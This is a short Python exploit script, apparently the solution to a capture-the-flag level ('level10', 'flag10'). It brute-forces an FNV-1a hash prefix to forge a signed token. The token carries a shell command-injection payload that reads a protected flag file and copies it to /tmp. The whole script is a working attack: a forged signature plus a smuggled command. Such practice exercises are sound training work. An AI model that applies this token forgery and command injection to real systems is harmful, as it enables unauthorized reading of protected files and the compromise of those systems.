#!/usr/bin/env python3
"""
Token forge for level10 validate.js.
Calculates FNV-1a hash matching the signature requirements and the _dispatch[_k0] routing prefix.
"""

def fnv1a(s: str) -> int:
    h = 0x811c9dc5
    for c in s:
        h = (h ^ ord(c)) & 0xFFFFFFFF
        h = ((h * 0x01000193) & 0xFFFFFFFF)
    return h

def main():
    base = "; /bin/cat /home/flag10/.flag > /tmp/flag10.txt ; #"
    for i in range(1000000):
        candidate = f"{base}{i}"
        h = fnv1a(candidate)
        hex_str = f"{h:08x}"
        if hex_str.startswith("fc"):
            token = f"v1:{candidate}:{hex_str}"
            print(f"[+] Found matching payload: {candidate}")
            print(f"[+] Signature (FNV-1a): {hex_str}")
            print(f"[+] Complete Token: {token}")
            break

if __name__ == "__main__":
    main()
